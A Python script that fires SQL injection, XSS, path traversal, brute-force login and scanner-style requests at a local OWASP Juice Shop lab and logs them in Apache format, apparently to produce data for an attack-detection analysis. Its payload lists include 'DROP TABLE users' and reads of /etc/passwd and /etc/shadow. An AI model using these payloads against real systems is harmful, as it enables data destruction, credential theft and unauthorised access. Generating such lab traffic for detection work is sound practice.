"""
ATTACK GENERATOR FOR JUICE SHOP
Simulates various attacks and captures logs in Apache format
"""

import requests
import time
import json
import random
from datetime import datetime
from pathlib import Path
from typing import List, Dict

JUICE_SHOP_URL = "http://localhost:3000"
LOG_FILE = "data/generated_logs/juice_shop_access.log"

# Simulate different attackers
ATTACKER_IPS = [
    "192.168.1.100",
    "192.168.1.101", 
    "192.168.1.102",
    "192.168.1.103",
    "192.168.1.104"
]

# User agents for different attack types
USER_AGENTS = {
    "normal": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
    ],
    "scanner": ["sqlmap/1.0", "sqlmap/1.5", "sqlmap/1.8"],
    "burp": ["burpsuite/2.0", "burpsuite/2021.8"],
    "nmap": ["nmap", "nmap/7.91"],
    "zaproxy": ["zaproxy/2.11.0", "zaproxy/2.12.0"],
    "nikto": ["nikto/2.1.5"],
    "masscan": ["masscan/1.0.6"]
}


class AttackLogger:
    """Log all HTTP requests in Apache Combined Format"""
    
    def __init__(self, log_file: str):
        self.log_file = log_file
        Path(log_file).parent.mkdir(parents=True, exist_ok=True)
        self.logs = []
    
    def log_request(self, ip: str, method: str, path: str, query: str = "", 
                   status: int = 200, user_agent: str = "Mozilla/5.0", 
                   response_size: int = 1024):
        """Log HTTP request in Apache Combined Format"""
        timestamp = datetime.now().strftime("%d/%b/%Y:%H:%M:%S +0700")
        uri = f"{path}?{query}" if query else path
        
        log_line = f'{ip} - - [{timestamp}] "{method} {uri} HTTP/1.1" {status} {response_size} "-" "{user_agent}"'
        self.logs.append(log_line)
        print(f"[LOG] {log_line}")
    
    def save_logs(self):
        """Write logs to file"""
        with open(self.log_file, 'w') as f:
            for log in self.logs:
                f.write(log + "\n")
        print(f"\n[DONE] Logged {len(self.logs)} requests to {self.log_file}")


def test_sql_injection(logger: AttackLogger):
    """Test SQL Injection attacks with randomized payloads"""
    print("\n[ATTACK] SQL Injection...")
    
    payloads = [
        "1' OR '1'='1",
        "1; DROP TABLE users; --",
        "1' UNION SELECT * FROM users --",
        "admin' --",
        "1' OR 1=1 --",
        "' OR 'a'='a",
        "1' AND '1'='1",
        "1' UNION SELECT NULL --",
        "' OR 'x'='x",
        "1' UNION SELECT password FROM users --",
        "admin' OR '1'='1",
        "1 UNION ALL SELECT NULL,NULL,NULL --",
    ]
    
    for _ in range(130):  # 130 SQL injection requests
        payload = random.choice(payloads)
        ip = random.choice(ATTACKER_IPS)
        user_agent = random.choice(USER_AGENTS["normal"])
        
        try:
            url = f"{JUICE_SHOP_URL}/api/users?id={payload}"
            response = requests.get(url, timeout=5)
            logger.log_request(ip, "GET", "/api/users", f"id={payload}", 
                             response.status_code, user_agent, len(response.content))
        except Exception as e:
            logger.log_request(ip, "GET", "/api/users", f"id={payload}", 
                             500, user_agent)


def test_xss(logger: AttackLogger):
    """Test XSS attacks with randomized payloads"""
    print("[ATTACK] XSS...")
    
    payloads = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert('xss')>",
        "javascript:alert('xss')",
        "<svg onload=alert('xss')>",
        "<iframe src='javascript:alert(1)'>",
        "<body onload=alert('xss')>",
        "<input onfocus=alert('xss') autofocus>",
        "<marquee onstart=alert('xss')>",
        "<details open ontoggle=alert('xss')>",
        "<video src=x onerror=alert('xss')>",
    ]
    
    for _ in range(130):  # 130 XSS requests
        payload = random.choice(payloads)
        ip = random.choice(ATTACKER_IPS)
        user_agent = random.choice(USER_AGENTS["normal"])
        
        try:
            url = f"{JUICE_SHOP_URL}/api/products?search={payload}"
            response = requests.get(url, timeout=5)
            logger.log_request(ip, "GET", "/api/products", f"search={payload}", 
                             response.status_code, user_agent, len(response.content))
        except Exception as e:
            logger.log_request(ip, "GET", "/api/products", f"search={payload}", 
                             400, user_agent)


def test_path_traversal(logger: AttackLogger):
    """Test Path Traversal attacks with randomized payloads"""
    print("[ATTACK] Path Traversal...")
    
    payloads = [
        "../../etc/passwd",
        "..%2f..%2fetc%2fpasswd",
        "..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../../etc/shadow",
        "..\\..\\..\\windows\\win.ini",
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//etc/passwd",
        "../../../etc/hosts",
        "..\\..\\..\\..\\etc\\passwd",
        "....\\....\\windows\\system.ini",
    ]
    
    for _ in range(130):  # 130 path traversal requests
        payload = random.choice(payloads)
        ip = random.choice(ATTACKER_IPS)
        user_agent = random.choice(USER_AGENTS["normal"])
        
        try:
            url = f"{JUICE_SHOP_URL}/api/users?file={payload}"
            response = requests.get(url, timeout=5)
            logger.log_request(ip, "GET", "/api/users", f"file={payload}", 
                             response.status_code, user_agent, len(response.content))
        except Exception as e:
            logger.log_request(ip, "GET", "/api/users", f"file={payload}", 
                             403, user_agent)


def test_brute_force(logger: AttackLogger):
    """Test Brute Force attacks with randomized IPs and passwords"""
    print("[ATTACK] Brute Force Login...")
    
    passwords = ["admin", "password", "123456", "password123", "letmein", "qwerty", 
                 "abc123", "monkey", "1234567890", "welcome", "root", "toor"]
    usernames = ["admin", "user", "test", "admin123", "root"]
    
    for _ in range(320):  # 320 brute force requests
        pwd = random.choice(passwords)
        user = random.choice(usernames)
        ip = random.choice(ATTACKER_IPS)
        user_agent = random.choice(USER_AGENTS["normal"])
        
        try:
            data = {"email": f"{user}@juiceshop.com", "password": pwd}
            response = requests.post(f"{JUICE_SHOP_URL}/rest/user/login", 
                                   json=data, timeout=5)
            logger.log_request(ip, "POST", "/rest/user/login", "", 
                             response.status_code, user_agent, len(response.content))
        except Exception as e:
            logger.log_request(ip, "POST", "/rest/user/login", "", 
                             401, user_agent)


def test_scanner_activity(logger: AttackLogger):
    """Test Scanner Activity detection with randomized scanners"""
    print("[ATTACK] Scanner Activity...")
    
    endpoints = ["/", "/api", "/admin", "/api/users", "/api/products", 
                 "/search", "/login", "/rest/user/login", "/api/search", "/basket", 
                 "/api/security", "/api/config", "/api/version", "/health"]
    
    scanner_types = ["scanner", "burp", "nmap", "zaproxy", "nikto", "masscan"]
    
    for _ in range(720):  # 720 scanner activity requests
        endpoint = random.choice(endpoints)
        ip = random.choice(ATTACKER_IPS)
        scanner_type = random.choice(scanner_types)
        user_agent = random.choice(USER_AGENTS[scanner_type])
        
        try:
            response = requests.get(f"{JUICE_SHOP_URL}{endpoint}", timeout=5)
            logger.log_request(ip, "GET", endpoint, "", response.status_code, 
                             user_agent, len(response.content))
        except:
            logger.log_request(ip, "GET", endpoint, "", 500, user_agent, 1024)


def test_normal_activity(logger: AttackLogger):
    """Test normal legitimate requests with random variations"""
    print("[ATTACK] Normal Activity...")
    
    normal_requests = [
        ("GET", "/", ""),
        ("GET", "/index.html", ""),
        ("GET", "/api/products", ""),
        ("GET", "/api/users", ""),
        ("GET", "/rest/user/profile", ""),
        ("GET", "/api/products?page=1", ""),
        ("GET", "/api/categories", ""),
        ("GET", "/api/reviews", ""),
        ("POST", "/rest/user/login", ""),
        ("GET", "/search", "q=product"),
        ("GET", "/basket", ""),
        ("GET", "/forgot-password", ""),
        ("GET", "/api/products?page=2", ""),
        ("GET", "/api/products?sort=name", ""),
    ]
    
    # Generate 400 normal requests with random variations
    for _ in range(400):
        req = random.choice(normal_requests)
        method, path, query = req
        ip = random.choice(ATTACKER_IPS)
        user_agent = random.choice(USER_AGENTS["normal"])
        
        try:
            if method == "GET":
                response = requests.get(f"{JUICE_SHOP_URL}{path}", timeout=5)
                logger.log_request(ip, method, path, query, response.status_code, 
                                 user_agent, len(response.content))
            else:
                response = requests.post(f"{JUICE_SHOP_URL}{path}", timeout=5)
                logger.log_request(ip, method, path, query, response.status_code, 
                                 user_agent, len(response.content))
        except:
            logger.log_request(ip, method, path, query, 200, 
                             user_agent, 1024)


def main():
    print("="*70)
    print("JUICE SHOP ATTACK GENERATOR")
    print(f"Target: {JUICE_SHOP_URL}")
    print("="*70)
    
    # Check if Juice Shop is reachable
    try:
        response = requests.get(f"{JUICE_SHOP_URL}/", timeout=5)
        print(f"[OK] Juice Shop is running (status: {response.status_code})\n")
    except Exception as e:
        print(f"[FAIL] Cannot reach Juice Shop at {JUICE_SHOP_URL}")
        print(f"  Error: {e}")
        print("  Please start Juice Shop first: npm start\n")
        return
    
    # Initialize logger
    logger = AttackLogger(LOG_FILE)
    
    # Run attacks
    test_normal_activity(logger)
    test_sql_injection(logger)
    test_xss(logger)
    test_path_traversal(logger)
    test_brute_force(logger)
    test_scanner_activity(logger)
    
    # Save logs
    logger.save_logs()
    
    print("\n" + "="*70)
    print("NEXT STEP: Run analysis")
    print("  python src/crewai_juice_shop_final.py")
    print("="*70)


if __name__ == "__main__":
    main()
